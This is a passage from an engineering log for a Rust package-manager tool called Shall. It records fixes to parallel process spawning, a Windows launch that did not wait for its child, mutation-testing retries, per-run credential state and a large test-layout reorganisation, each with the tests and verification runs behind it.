So the win is the fan-out and not the host: on the runner's own table, one wave is its slowest
child — `npm list`, 2.02 s — which is `sbom`, `export` and `audit` going from ~4.25 s to ~2.0 s. A
machine with seventeen managers and two cores goes from nine waves to one. Route 3 (measure, decide
it is not worth it, close) was available and the numbers did not support it.

**The ruling is `C9`; the rule is II.73; the reason is V.223.** A third knob — `spawn_parallel`,
**16**, `network_parallel`'s number and `network_parallel`'s argument — bounds the children Shall
only *asks*; `max_parallel` keeps its core-count default and bounds the children Shall *tells* to
change something. The axis is what the child does, so it does not depend on which command reached
the fan-out: `sync`'s own reads (the planner's per-spec check, the resolver's fallback chain, the
removal guard's essential lists) read the same number as `list`'s. `generate:` stays on
`max_parallel`, because a user's script is not a manager and its cost is unknown.

**Two things came with the width.** *One future per manager*: the packages of one backend share a
listing, so a fan-out over packages spent slots on siblings waiting for the same child;
`managed_pkgs` now groups by `app::stale_lock::lock_key` and asks one manager at a time — which is
also `#111`'s stated hazard, `pacman`/`yay`/`paru` being three programs over one database. And *the
budget reaches the instrument*: `report_if_over` is handed `spawn_parallel`, `latency::slot_reading`
is pure, and a wide run now says **"this run had 16 slot(s) for child processes and used 3 of
them, over 17 child command(s)"**, adding that the fan-out never reached the width it was
allowed. A
one-wide run is still the collapse verdict's — one defect, one sentence.

**Watched failing first, in three directions.** Against the unmodified code, with the signature
already taking a `&Config` so the red was behaviour rather than a compile error:
`two_cores_do_not_bound_how_many_managers_are_asked_at_once` (peak **2** of 7),
`the_spawn_budget_caps_the_fan_out_at_three` (peak **7** against a budget of 3 — the budget was
being ignored entirely) and `two_programs_over_one_database_are_asked_one_at_a_time` (`pacman` and
`yay` both in flight). All three pass now, and the older width tests in that file were re-pointed
at `budget(2, 2)` / `budget(4, 4)` so they still assert what they always said.

**What this does not prove.** The mock measures the *scheduling*, not a manager. On this dev host
`shall sbom` reports only **2 child commands** — the machine has two live managers — so the effect
is invisible here by arithmetic, which is exactly the arithmetic the issue was about; the runner
table and the mock are what stand in for a seventeen-manager two-core host. No container leg has
been re-run since the widening.

### Tier 37 — a launch that did not wait (`PLAN.md` #133): BUILT

**One missing flag, and it was the whole Windows half of "spawn a child and wait for it".**
`Sandbox::wrap`'s `Confinement::None` branch wraps every uncovered command as
`cmd /c start "" /low /b <cmd> <args…>`, and `start` **without `/wait` returns as soon as the
process is created**: `cmd /c` exits, `Sandbox::run`'s `status()` reports `start`'s status —
almost always 0 — and the child is abandoned to the console, outside the job tree. Four
observable consequences, all of them from one line: `shall run` reported success before the
program ran and reported a failing program as 0; the child's output arrived after Shall had
printed its own exit line, so anything piping `shall run` got a truncated answer; `Stopping`
could no longer reach the child; and this is **the default** on a Windows host without Windows
Sandbox, which is most Windows hosts. `shall shell`'s ephemeral path
(`src/app/shell/mod.rs:207`) reaches the same builder, so the interactive door was detached the
same way.

**Why nothing saw it.** The local chain type-checks `cfg(windows)` and executes none of it, and
the Windows sweep runs in an image with a real confinement mechanism, so the `None` branch is the
one branch it never takes. Found while fixing **#132** — the same shape as `shall run` frozen, one
layer down.

**The fix is `/wait`, and the argv is now data.** `Sandbox::windows_unconfined_argv` returns the
line rather than assembling a `Command` inline, for the reason the defect survived: a legacy that
can only be read on one platform has to be assertable on the others. The title slot (`""`), the
priority class (`/low`), `/wait` and `/b` are one line and the command follows it — a test that
looks for a single word passes on an argv that runs nothing, so
`tests/app/sandbox/the_unconfined_windows_launch_waits_for_its_child.rs` compares the whole
vector. **Written first and watched failing**, on the missing flag exactly:
`["/c", "start", "", "/low", "/b", "cargo", …]` against
`["/c", "start", "", "/low", "/wait", "/b", "cargo", …]`.

**Siblings, checked rather than assumed.** `Confinement::None` on Unix returns `Wrapped::bare` and
is already synchronous — untouched. `Sandbox::run` has exactly one caller (`src/app/run.rs:138`);
`shall shell` spawns and `wait()`s the wrapped command itself, so it inherits the fix. The
**`.wsb` path is not fixed and cannot be by this flag**: `WindowsSandbox.exe` launches a VM and
returns, so a sandboxed `shall run` reports the launcher's status while the command runs inside a
machine nobody is watching. It is named in **#133** and needs its own answer (a wait, a marker, or
an honest refusal) rather than a `/wait` that does not exist on that launcher.

**Verified, 2026-11-02.** `cargo build --all-targets`, `cargo test --no-fail-fast` (3065 passed,
0 failed), `cargo clippy --all-targets --all-features --locked -- -D warnings`, `cargo fmt
-- --check`, and `cargo check --target x86_64-pc-windows-gnu --all-targets` with `-D warnings` —
the last one compiling the `cfg(windows)` block this changes — are all clean.

**Measured 2026-11-02 under Wine 11.0 — and this is the first time any of Shall's `cfg(windows)`
code has run on this host.** A scratch crate depending on `shall` was built for
`x86_64-pc-windows-gnu` and the two lines run under `wine`, through a real `cmd` implementation:

```
BEFORE (#133 unfixed, no /wait)          mode=before code=Some(0)   <- the child exited 7
AFTER  (shipped Sandbox::wrap)           argv=["/c", "start", "", "/low", "/wait", "/b", "cmd", "/c", "exit", "7"]
                                         mode=after  code=Some(7)
```

The bare shell agrees on the other half, the ordering: with no `/wait`, `PARENT-SPEAKS` printed
before `CHILD-SPEAKS`; with `/wait`, the child first. Microsoft's own reference for `start` says
`/wait` "starts an application and waits for it to end", and that is the documented half of this.

**What that does not prove.** Wine's `cmd` is an independent reimplementation, so this is evidence
about the flag in an implementation of `cmd` — not about `cmd.exe` on Windows, and not a
substitute for the sweep. What it does retire is "nothing in any harness on this host executes it":
the title slot, the priority class, `/wait`, `/b` and the empty environment now cross the boundary
once, and the exit code differs before and after exactly where the issue said it would. The branch
still closes on a host without Windows Sandbox, or on the stub `cmd` #133 proposes.

**The recipe, because getting a Windows binary out of this host took an afternoon's worth of
edges.** `nix-shell -p wine64` gives Wine 11.0; the mingw gcc wrapper is at
`/nix/store/0vc2plg2dzk5153i8ky2dag2da7fnqmr-x86_64-w64-mingw32-gcc-wrapper-15.3.0/bin`, and it
links neither `libpthread.a` nor `libmcfgthread.a` — `nix-build '<nixpkgs>' -A
pkgsCross.mingwW64.windows.pthreads` supplies the first and the store's
`mcfgthread-x86_64-w64-mingw32-2.3.2` the second. `LIBRARY_PATH` and `NIX_LDFLAGS` are both
consumed by that wrapper and never reach `ld`, so the working shape is a linker shim
(`CARGO_TARGET_X86_64_PC_WINDOWS_GNU_LINKER`) that passes the two `-L` flags ahead of `"$@"`.
The build is also the first time this tree has been *linked* as a Windows program rather than only
type-checked — the scratch binary links `libshall` and its whole dependency tree into a `.exe`,
which `cargo check --target` cannot show because it stops at metadata.

### Tier 38 — a verb that converged the machine to edit one line (`PLAN.md` #130): BUILT

**`C7`'s defect on the sibling verb, one level down.** `handle_schedule`
(`src/verbs/declare.rs`) ended in a whole-machine `handle_sync`, so
`shall schedule remove tidy` — one block out of `schedules`, one timer off the machine — converged
everything the configuration asked for on the way past. Filed rather than fixed while `C7` landed,
because `PlanScope::Named` is keyed on package keys and a `schedule:` is a *resource*, applied by
a non-package phase: narrowing it needed a ruling, not a flag reuse.

**Ruled `C8` (2026-11-02).** Rule in **II.72**, reason in **V.222**. The mechanism was already in
the tree: `C7`'s extension gave `apply <line>` a resource arm (the phase's own applier over a
one-line state) and `apply --delete` its mirror through `Extras::undo_one`. So `apply_one` became
`pub(crate)`, the removal half of `remove_one` became `undo_statement` (and `remove_one` calls
it), and `handle_schedule` calls both instead of `handle_sync`. One phase table serves every
one-line command. The pending sentence `apply` prints was lifted into
`say_what_is_pending`, so the two verbs say the same thing about the rest of the config.

Three things the ruling binds beyond the converge itself: a `schedule:` inside a `when` that does
not match this host is **named, not armed**; a `schedules` file that no longer parses still lets
the line out (the machine half is skipped with a warning) because removing a broken line is the
repair; and `schedule remove` reads the statement *before* the write, since the line is what
carries the key the teardown needs.

**Tests first, watched failing, both directions**
(`tests/e2e/a_schedule_edit_converges_only_its_own_line_tests.rs`). The witness is a pending
`dir:` — no root, no manager, no network: both `schedule add` and `schedule remove` created it
before the change and neither does after it. The addition is driven for real rather than in
`-n`, with a stub `systemctl` on `PATH` (`run_with_path`) so the schedule phase runs — unit file
written, `enable` issued — without reaching this machine's session.

**What landing it found: the fixture was measuring the developer's machine.** The first version of
the addition test provisioned for real, and `dirs::config_dir()` reads **`XDG_CONFIG_HOME`**, which
is set on this host, before `HOME`, which the fixture already overrides. The test wrote and
enabled `shall-tidy.{service,timer}` in `~/.config/systemd/user` while `HOME` pointed at the
temporary root — the exact class of drift `tests/harness/mod.rs` was written to end, one variable
further out. The units were disabled and removed by hand; the harness sets `XDG_CONFIG_HOME` now.

**Verified, 2026-11-02.** `cargo build --all-targets`, `cargo test --no-fail-fast`,
`cargo clippy --all-targets --all-features --locked -- -D warnings`, `cargo fmt -- --check`, and
`scripts/decision-count.sh --check` (the register grew to 246 with `C8`). **Not verified:** the
macOS `launchd` and Windows Task Scheduler provisioners are not exercised by these tests — the
narrowed path calls the same `Schedules::apply` those platforms already use, but only the systemd
arm has been run, and only through a stub.

### Tier 14 — two instruments that reported without asserting (`PLAN.md` #40): BUILT

28. ~~**`MockExecutor`'s `unstubbed` ledger is written and never read, and all four of
    `core/latency.rs`'s skip paths are bare `return`s.**~~ **BUILT (ruling 2026-09-29).** Both are
    the same defect II.23 names, and the second is inside the test double that is supposed to be
    immune to it.

    - **`unstubbed_registrations()` reads the ledger; `deny_unstubbed()` fails a fall-through at
      drop.** Per-test, because the measurement says so and not in either direction: with the
      check forced on for every mock, **172 of 699 suite tests** carry a fall-through (934 across
      them, 301 distinct command lines) — but **106 of those leave only existence probes
      unanswered**, and `check_command`'s `true` default is deliberate, so redrawing them would
      redden a quarter of the suite for having no opinion. The **66** with an unanswered
      `execute()` — Shall's own installed-set and provider queries, `brew list --versions` in 15,
      `sudo -n timeshift --create` in 12, `cargo install --list` in 10 — are the real half, and are
      now reachable one test at a time. **The two flags are independent, and the unanswered-call
      check runs first**, so `allow_unmatched_registrations()` cannot switch off the other.
    - **One token, `shall-latency-unmeasured:`, from every path that declines to measure**: a class
      with no wall-clock budget, a class with no fan-out shape, a run without `--timings`, a
      fan-out under `min_children`, and a plan under two packages. **A run that was measured and
      passed emits nothing** — that is the one `None` meaning the opposite of a skip, and it was
      the worst of them, because the caller could not tell it from a skip. **Owner ruling: below
      the default channel**, since it fires on most commands and a user who typed a package name
      must not be shown a line about a budget that does not exist; **a gate drives each path and
      fails if the marker is absent**, and the grep is the convenience rather than the guarantee.
      Assertions are per path by sentence, not by count — the count version failed on the first
      case because `sync` declines twice, and the wrong repair was to weaken the second emission.
    - `Shape::is_measurable` and `scheduling_is_measurable` hold the conditions the markers are
      guarded by, in one place each, so the rule and the reporter cannot disagree about when a
      rule is in force. The `--timings` arm is asserted through the predicate rather than driven,
      because `core::timing::enable()` is a one-way process global and driving it would make the
      binary order-dependent. Rule extended in `II.23`, rationale `V.215`, decision `C4`.

    **Not done, and the number to work from is 66.** The instrument is in place; converting the
    66 is per-test work — register what the query should answer, or switch the flag on and say
    why the one remaining call does not matter. The measurement above is what a triager needs and
    is recorded here so the next session does not re-derive it by flipping a flag in `Drop`.

### Tier 25 — twenty `npm prefix -g` to learn one prefix (`PLAN.md` #80): BUILT

40. ~~**Unbounded per-package x per-probe subprocess storm.**~~ **BUILT — and the defect was not
    the fan-out's width.** `GenericQueryable::info` enriches the entry it found with whatever the
    backend's `property_probes` rows can add, and each row runs a **subprocess**: npm's
    `install_path` from `npm prefix -g`, pnpm's `bin_path` from `pnpm bin -g`, pipx's from `pipx
    environment --value PIPX_HOME`. The outer fan-outs ask `info` about many packages at once, so
    `shall info` over twenty packages ran twenty `npm prefix -g` to learn one prefix.

    - **The argv is what makes that a defect rather than a design.** `PropertyProbe::resolve`
      substitutes `{name}` and `{base}` into the probe's **template** and hands `args` to the
      subprocess untouched — so the answer depends on `cmd` + `args` and on nothing else, and a
      memo keyed by the argv is keyed by everything the answer depends on. npm's row is the
      fixture that makes it visible: `{base}/lib/node_modules/{name}`, package-named in the answer
      and package-blind in the question.
    - **The memo lives in `core::installed`, not beside it**, for the reason `essentials` gives in
      that same file: *a second map with a second policy invents a second version of R2's staleness
      window.* It inherits the generation counter and `forget_all` outright — no new round, no new
      invalidation, and no call to forget to wire up — plus the per-run scoping that keeps one
      test's mock answer out of the next test's.
    - **The lock is held across the question**, because two callers asking the same thing at once
      must produce one subprocess; **a failure is not memoised**, for the reason `once` gives; and
      **the round travels in the answer** — that last one kept rather than proved, because
      `forget_all` bumps the generation and clears the map adjacently, so a question already in
      flight writes into a slot no caller can reach. The code says so instead of implying
      otherwise.
    - **The invariant the memo rests on is a gate over every shipped row**: a probe argv that named
      the package would be answered once per run with whichever package asked first, and
      `a_probe_argv_never_names_the_package` holds the rows to it. Planting `--name={name}` into
      npm's argv was watched to fail it.
    - **The width needed no change and is not in the gate's `CAPS`.** It is the number of probes a
      user declared in their own row, and the comment at the call site says why — *"a user who
      declared four property probes asked for four questions, not for them to be rationed"*. That
      is a decision about what a row means, so it stays beside the code, and the gate now records
      why `join_all` is absent from it: it takes no width at all, so a second one has to argue with
      that paragraph.
    - **Four tests**: the count, the per-package half (a memo that collapsed the whole answer would
      satisfy the count and lose the property), a mutation making the next question real, and the
      mid-question case — the last one written before the round stamp's role could be discussed
      honestly at all, and reported as not isolating it.

### Tier 36 — a catch is a verdict that reproduces (`PLAN.md` #116): BUILT

51. ~~**The mutation gate can report a mutant caught when nothing caught it.**~~ **BUILT, and the
    property it states is narrower and cheaper than the issue's own cost note assumed.**

    - **The hazard, measured rather than argued.** Reproducing `#115` locally,
      `src/app/sync/guard.rs:1395:21: delete !` came back `CAUGHT` on the strength of one
      unrelated test: `startup_budget_tests` reported `registering 56 backends took 126.3ms, over
      the 120.0ms budget`. The mutation is one `!` in a function that test never calls; the
      measurement was the host's, with three concurrent `cargo` builds running. Unloaded, the same
      file passes in 0.07 s. **The direction is the dangerous one**: a false catch is an invisible
      gap — the mutant never reaches the survivor list, nobody writes the test, and the shard
      exits **0**.
    - **The property, stated so it can be checked: a mutation is credited only if the failing
      test fails again on an immediate re-run.** `cargo mutants` reports a catch when the test
      command exits non-zero, and an exit code cannot tell "this test failed because of the
      mutation" from "this test failed because the host was busy". So the question moved **into
      the runner**: the mutation job runs the suite under **nextest with `--retries 2`**, and a
      test that fails and then passes on the retry is `flaky` — the run exits 0, **the mutant is
      not credited**, it survives, and the gap reaches the survivor list, which is where the work
      is scheduled. **The conservative direction is the safe one**: a survivor is a piece of work,
      a false catch is an invisible gap.
    - **Both directions are one mechanism.** A flaky *baseline* used to print `ERROR cargo test
      failed in an unmutated tree, so no mutants were tested` — a shard that answers nothing —
      and a flaky *mutant run* laundered a catch. Both are "did this failure reproduce".
    - **The retry, not a re-run of the suite.** The issue priced candidate 3 at "doubles the cost
      of a caught mutant", which is true of re-running the suite and false of a retry: **only
      the failing test is re-run**, so a genuine catch pays one test's duration twice, not a
      second run of three thousand. The shards sit near their six-hour ceiling, so that
      difference is the difference between a gate that runs and a gate that is cancelled.
    - **Why not the repo's own best-of-three, which is the doctrine everywhere else.** It is
      right for every gate *except* this one, because this is the one place where a reddening
      test is *evidence*. **And on that measurement it would destroy the test**:
      `startup_budget_tests` measures the **first** construction in a process, because the eager
      TSC calibration it exists to catch is a one-off global — so a second measurement is fast
      *because the defect had already been paid*, and the test would pass over the very thing it
      was written for. **The measurement wants a fresh process; the retry wants a second
      opinion.**
    - **The runner's isolation is part of the bargain.** One test per process means the tests
      cannot contaminate each other's verdicts inside the mutation job, which closes the `#121`
      family (a process-global the tests share) for the gate even where the suite still runs them
      together. Measured cost: **165 s against 148 s** for the same 3,017 tests, about 11%.
    - **The policy is asserted, because a policy nobody checks is a convention.**
      `tests/review/the_mutation_gate_retries_a_failed_test.rs` — the first file in the
      `tests/review/` folder `#120` names — reads `ci.yml` and asserts the runner, the retry, the
      install step, and the artifact that keeps the runner's own `TRY n FAIL` lines, so a catch
      that was not a catch is on the record. **It was watched failing**: with
      `--retries 2` removed, it fails with *"the mutation job must ask for a retry, or a flaky
      test is a catch"*.
    - **What is still open.** The **known instance** — the 120 ms registry budget — still
      reddens under load, and the retry is a second opinion rather than a repair. Its honest fix
      is a measurement in a **fresh process**, and it has not been done.

### Tier 35 — the credential answer belongs to the run (`PLAN.md` #121): BUILT

50. ~~**The web backend's credential-probe test fails on a coin flip.**~~ **BUILT, and the ruling
    the issue asked for turned out to be a reading of the spec rather than a new decision.**

    - **The race, in one sentence.** `SUDO_PRIMED` was a process-wide `static`, and every test in
      a binary shared one answer to "has the credential probe been asked"; a test that wanted to
      *watch* the probe was at the mercy of whichever test reached it first, so the web backend's
      test failed on nothing but libtest's thread order — and took the mutation gate's baseline
      down with it (`ERROR cargo test failed in an unmutated tree, so no mutants were tested`).
    - **The saving was never per process.** `S88`'s rule says credentials are *"primed once per
      run"* — and a run is one process and one executor family: `App::new` builds the one
      `CommandExecutor` a run has (`src/app/context.rs:199`), every backend of that `App` holds a
      **clone** of it, and the clones share their `Arc`s. So "once per process" and "once per
      run" were the same number in production, and only the *tests* could tell them apart. **The
      three `static`s are now `src/core/sudo.rs`'s `SudoState`,** held by the executor in an `Arc`
      exactly like `installed` — the memo that was moved out of a global for the same reason, one
      field above it. **Nothing a user can observe changed**: a run still asks once, and the
      120-second password bound is still paid once per run rather than once per escalated command.
    - **The reset is deleted, not repaired.** `forget_sudo_refusal()` existed to clear the
      process-wide cells from a test; with the cells per run there is nothing for it to clear, so
      it and its three call sites are gone. The web backend's test no longer resets anything and
      no longer needs to: its own executor is its own run, so the probe it asserts about is the
      probe that ran.
    - **Two tests, and the second one is the whole of `#121`.**
      `a_run_asks_for_credentials_once_and_its_clones_inherit_the_answer` (a run asks once; a
      clone does not ask again) and `a_second_run_asks_for_its_own_credentials` (two runs are two
      answers). **The second was watched failing**: with the state shared the way it used to be,
      it reports *"the second run inherited the first run's answer and never asked"* — 0 probes
      where it expected 1.
    - **The mirror rule gave the tests a home and the size gate came with it.** The tests are in
      `tests/core/sudo/`, because `src/core/sudo.rs` owns that folder — the rule `#120` set. And
      moving the subject out took `src/core/executor.rs` from 3,150 to **3,052** lines, so the
      `TOO_BIG_FOR_NOW` ceiling came **down** with it (3,150 → 3,060) rather than up: **no gate
      was raised to let this land.** The refusal-memo test stayed inline in `src/core/sudo.rs`,
      because it reads the memo's own cells and a test crate links the library without
      `cfg(test)`.
    - **What was not touched.** The probe still runs once per run, the refusal is still remembered
      in both directions, the priming mutex still admits one task at a time, and
      `SUDO_PASSWORD_TIMEOUT_SECS` is still a process-wide `OnceCell` — that one is a
      *configuration* value set once at startup, not run state. **The instrument's own false-catch
      hazard is `#116`, and it is not fixed by any of this.**

### Tier 34 — a function with no test, and a tree with no home for it (`PLAN.md` #115, `#120`): BUILT (first instance)

49. ~~**The removal guard's undo door had never been tested.**~~ **BUILT, and the reason it was
    never written turned out to be a layout, so the two shipped together.**

    - **The door.** `enforce_own_work` (`src/app/sync/guard.rs`) is the guard a failed sync asks
      when it undoes what it just installed: protection applies, the ceilings do not, and one
      protected package refuses the whole unwind. **It had zero callers in any test file** — a grep
      of `src/` and `tests/` returns its definition and its two production callers
      (`core/transaction.rs`'s rollback and `app/sync/mod.rs`'s `heal`) and nothing else — while the
      file's other six exported front doors carried roughly fifty tests between them.
    - **The nightly's mutation gate said so three times over**, and said it in the only way that
      counts. `delete !` in `enforce_own_work` **inverts** the refusal: it refuses when there is
      nothing to refuse and waves through when there is, so a failed sync uninstalls a package the
      user protected. `delete match arm Objection::Protected{key, reason}` and `…UnverifiedEssentials
      {key, backend}` stop the refusal naming what it saved. **All three survived the whole
      suite.**
    - **The four tests, and the rhythm that is not a bug fix's.** The code is *correct today* —
      nobody broke it — and the mutant is the artificial break, so each test is **green on today's
      tree and red against its named mutant**, and a test that passes on both is worthless. The
      re-run reports **three mutants tested, three caught, none missed**, each caught by the named
      assertion rather than by an accident of timing.
    - **The fourth survivor needed a different answer.** `Reaped::allowed` → `1` was an *equivalent*
      mutant: the getter's only reader was the text of a `debug_assert!` whose condition reads the
      private field instead. The fix was to give it a reader that matters — the control test
      unwinds **two** packages and asserts the token says two — so the count is a fact rather than
      an arithmetic coincidence.
    - **Why the test had nowhere to go.** `src/app/sync/guard.rs` carried its tests inline, in a
      `#[cfg(test)] mod tests` that saw the file's **private** items; a test crate links the
      library *without* `cfg(test)`, so a test that needed both had no home. **The layout is the
      fix.** `src/a/b/c.rs` owns `tests/a/b/c/`, one file per assertion, with the shared helpers in
      the module file beside them.
    - **The cost of the move, stated because it is the price of the next 186 files.** Eight items in
      the file are `pub` for the tests' sake — `MAX_LISTED`, `TOTAL_KEY`, `allow_the_count`,
      `announcement`, `too_many_changes`, `protected_names`, `enforce_total` and
      `charge_unmodelled` — and each says so in its own doc comment. **The rule this sets for the
      sweep: widen visibility rather than rewrite the test**, because
      `a_pub_fn_nobody_calls_is_dead_tests` says a `pub fn` reached only from tests is what a test
      double looks like, and policing those "would make this a gate people delete". **None of the
      eight mints authority** — C3 keeps `Reaped`'s fields private because a token must not be
      mintable, and these ask the guard rather than standing in for it.
    - **The file is 1,550 lines**, down from 3,473, and it was over the recorded 3,500 ceiling
      *because of* its own test module — the exemption row said so in as many words. So the
      `TOO_BIG_FOR_NOW` row is **retired rather than raised**, which that gate requires of a file
      that stopped being too big.
    - **The scan is recursive now, because the tree is.** `every_test_file_is_in_the_suite` walked
      the top level of `tests/` and matched `mod <name>;` lines, so a folder's contents would have
      been invisible to it — the exact failure it exists to prevent, one directory down. It now
      walks the tree, checks every `.rs` file against the module file that owns its directory, and
      every directory against the module file that owns its parent. **A directory with no Rust
      anywhere beneath it is data, not a module**: `tests/fixtures/` holds 47 captured command
      outputs and no source, and requiring a `mod` declaration for it would declare nothing.
     - **What is not claimed.** The code was never wrong. The instrument's own false-catch hazard
       is `#116`, and it is not fixed by any of this.

### Tier 34 continuation — the remaining `#120` test-layout sweep: DONE (2026-10-25)

The first mirror move proved the shape; this is the rest of the same rule, not a new behavior
change. On 2026-10-23, 160 tests moved out of eight source files into `tests/` mirrors:
`parsers/{language,windows,ecosystem,dnf,common,pacman}`, the entrypoint helpers from `main`,
and `verbs/plan`. The moved tests remain wired into the single `suite` target, and the library
builds without those eight inline modules. The source-side frontier was **175 files** at that
point, down from 183; the next files were `model/resolve.rs`, `model/vars.rs`,
`app/scheduler/mod.rs`, and `backends/service.rs`.

The move widened only helpers that the external test crate must call, with a constraint note on
each such item; it did not change user-visible behavior. Before the resolve move,
`cargo build --all-targets`, clippy, and formatting passed, and `cargo test --lib` had 1,800
passing tests. The full suite reached an existing host-dependent `argv_drift_tests` failure:
1,231 tests passed, while the gate could not read
help from installed `apk`, `brew`, `bun`, `composer`, `conda`, `dnf`, `gem`, `go`, `pacman`, or
`pipx`. That environment/tool-discovery failure is recorded in `HANDOFF.md` rather than hidden.

On 2026-10-24, the same move took `src/model/resolve.rs`'s 56 tests into
`tests/model/resolve/`. `tests/main.rs` now owns the mirror through `tests/model/mod.rs`, and the
integration target ran all 56 moved tests successfully. The library count fell from 1,800 to
1,744, with the one unrelated host collision still present in `app::shim_manager`; the moved
tests did not introduce a failure.

The same day moved `src/model/vars.rs`'s 38 tests into `tests/model/vars/`. Its integration
target ran all 38 tests successfully; `parse_number` is public only so the external test crate
can exercise the parser directly. The source frontier is now 173 files and 254 tests have moved
in this session.

The sweep then moved 33 scheduler tests from `src/app/scheduler/mod.rs` into
`tests/app/scheduler/`, followed by 30 service-backend tests from `src/backends/service.rs` into
`tests/backends/service/`. The service tests use the existing harness guard fixture rather than
shipping the inline-only unit-test token constructor. Both mirrors build successfully; the
frontier is now 171 source files and 317 tests have moved in this session.

The cumulative verification is exact: `cargo test --lib` reports 1,558 passing tests, while the
single integration target reports 1,473 passing and the one known host-dependent argv-drift
failure. The 244 tests moved in the two latest batches account for the corresponding library
decrease and suite increase.

The next batch moved 29 tests each from `src/utils/file.rs`, `src/core/extras_lock.rs`, and
`src/config/grammar/mod.rs` into their mirrors. The three focused integration runs passed all 87
tests; `ends_mid_line` is public only so its external mirror can exercise the one-byte file-tail
boundary. The frontier is now 168 source files and 404 tests have moved in this session.

**The sweep is finished (2026-10-25).** The library target carries **zero** tests —
`cargo test --lib` reports 0 and no `#[cfg(test)]` module remains under `src/` — and the
inline-test exception table shipped with a two-way gate
(`tests/review/every_inline_test_module_is_on_an_exception_table_with_a_reason.rs`) whose table
starts empty. The last three pieces of the sweep:

- **The five `#117` sync-engine subjects** — `prune_snapshots_after_sync`,
  `execute_transaction`'s counters, `heal` (through a new `SyncEngine::heal_transaction_config()`),
  `rebuild_kernel_modules`, and `sync`'s `PurgeUndeclared` arm — each got its own mirror under
  `tests/app/sync/`, watched failing before the fix.
- **The flat `tests/*.rs` files are gone.** All 158 top-level test files moved to their
  classification home — `tests/review/` (53), `tests/e2e/` (42), `tests/integration/` (5),
  58 mirrors under the `src/` folder that owns them, and five integration-class files with no
  single owner kept whole under `tests/integration/`. `tests/main.rs` now declares 16 module
  trees instead of ~160 flat files.
- **The path-shaped metadata moved with the files.** 48 stale `tests/<stem>.rs` citations were
  re-pointed across 30 files — exemption-corpus paths in the citation gates, self-skip paths,
  fixture `include_str!` paths, and cross-test reads such as
  `the_class_table_is_read_not_copied_tests`'s read of `latency_budget_tests` — because the
  citation gates check that every path a comment names exists.

**2026-11-08: the mirrors were there; the guards were not pinned.** The nightly `42361477256`
still reported 12 missed mutants in `src/app/sync/mod.rs`, and every one of them was a guard
that decides what the code *says* — three around `prune_snapshots_after_sync`'s `debug!`, three
around `heal`'s recovery summaries — plus `execute_transaction`'s removal counter, which the
partial-run test could not see because that run never removed anything. Four tests now pin
them and each was watched red under its mutant; `heal`'s `kept` arm of the save gate was
**deleted** rather than pinned, because a refused removal changes the journal and not the
registry, so the arm could only rewrite an unchanged `state.json`. `PLAN.md`'s `#117` entry
carries the detail; `#138` carries the data-lock shard that is red for time, not for a
survivor.

**2026-11-08: the data-lock shard's three timeouts were the count, not the wait (`#138`).** All
three were mutants of `held()`, and each made every e2e command sleep out `WAIT_SECS`: the
process-wide count let `for_this_write` decide a write was covered by a lock held *somewhere*,
and when a mutant made it lie `false` the second `flock` handle in the same process contended
with the first for two minutes. The fact is now per directory — `held_on(path)` reads a set of
canonical paths, recorded and removed as one key on the handle — and a second handle that meets
this process's own is refused at once from the owner stamp rather than slept on. Built with the
ruling: `C12` in `decisions.md`, rule **II.76**, reason **V.226**. The tests pin the family —
`held_on` both ways and after a drop, the write door taking a lock when it holds none and
declining when **the directory it is pointed at** is held, **taking a different directory's lock
while another is held**, the re-entrant door's self-contended acquire returning in under a second
with "already holds", and the contended wait still exercised against a whole other process (a
child re-invokes the test binary). A direct acquire keeps waiting for a same-process holder —
`watch` depends on it — so only the door whose purpose is re-entry refuses.

Two hand mutations, watched red and reverted. `held_on` restored to the old process-wide flag
failed **11 tests in 1.7s**, the per-directory case and both directions among them. `held_on ->
false` failed in **0.02s**, at the assertion that the process is inside the lock it just took —
and the owner-stamp refusal is what stops the later `for_this_write` from sleeping out the wait
in the e2e legs, since it answers from the stamp rather than from the same function the mutant
replaced. The shard's whole cost was that sleep; the 21 tests in the module now run in 4s.

The full chain is green on this host: `cargo fmt -- --check`, clippy
`--all-targets --all-features --locked -- -D warnings`, and the full suite
(**3,047 passed, 0 failed** — the fresh-process `startup_budget_tests` fix from `#123` and the
load-sensitive timing test both pass). The Windows cross-check and `scripts/unix-check.sh`
could not run: no Docker, no MSVC toolchain on this host; both are recorded as said-so skips
under `HANDOFF.md`.

### Tier 33 — a ratio that measured the host (`PLAN.md` #107, and `#111` for what is left): BUILT

48. ~~**`sbom` and `export` ask their managers one at a time.**~~ **BUILT, and the title was wrong
    about the mechanism: the gates were reading the host.** Two instruments judged these two
    fan-outs and both were confounded on the machines that ran them — the overlap ratio
    (`sum(child)/wall`) falls when process startup costs what the child itself costs, and the wave
    ceiling is calibrated on a child count the run's own `max_parallel` (the core count, **2** on
    both CI runners) cannot supply however well the run is scheduled.

    - **The measurements, from the run that printed them.** Windows: seven children summing to
      5.23s inside 4.25s (**1.2x** against a floor of 1.25x, 4 waves). Linux: seven summing to
      1.89s inside 1.68s (**1.1x**, 6 waves). Both runs had two children in flight at the busiest
      instant; one pair is `npm list` beside `dotnet tool`, both starting at 1.65s.
    - **`core::timing::width` is the reading that cannot be fooled.** It is computed in the same
      `schedule()` sweep as the wave count, so the two cannot disagree about a hand-off, and it is
      appended to the one `Timings:` line whose prefix is byte-identical because the gate parses it.
      A `for` loop that awaits each child is exactly 1 wide whatever a child costs on that host.
    - **`Shape::shape_measurement_gap` is unchanged and is still the rule for the ratio**; what
      changed is which command is judged by it. `latency::report_shape` records a run wider than one
      as *unmeasured* at `info` instead of warning — on a two-slot host the ratio and the wave
      ceiling cannot be satisfied by any scheduler, which is `#90`'s finding one bound further out —
      and the `shall-latency-unmeasured:` token is emitted on that path like every other.
    - **What is given up, stated rather than buried:** a fan-out that uses two slots where it had
      sixteen is no longer reported by any number in this tree. Filed as `#111` with the two
      candidate routes (a budget for manager work, grouped by `app::stale_lock::lock_key` so two
      programs never sit over one manager's database, or the fan-out taking the work's own width)
      and with *measure it first* as an acceptable outcome.
    - **The gates.** `tests/the_other_fan_outs_fan_out_too_tests.rs`'s `assert_not_serial` asserts a
      width of at least 2 for these two commands — the defect the title named is a serial loop, and
      that is what a width of 1 is. `tests/latency_budget_tests.rs` keeps asserting the ratio and
      the wave ceiling over `list`, where they were calibrated. Nothing was deleted or loosened;
      two assertions moved to the reading that means the same thing on a 2-core runner as on a
      16-core one.

### Tier 32 — a control that counted the scaffolding as if it were the finding (`PLAN.md` #89): BUILT

47. ~~**Guard-reachability control test builds a vacuous fixture on hosts where adopt finds
    nothing.**~~ **BUILT — and the fixture was the bug, not the skip.** `init` scaffolds
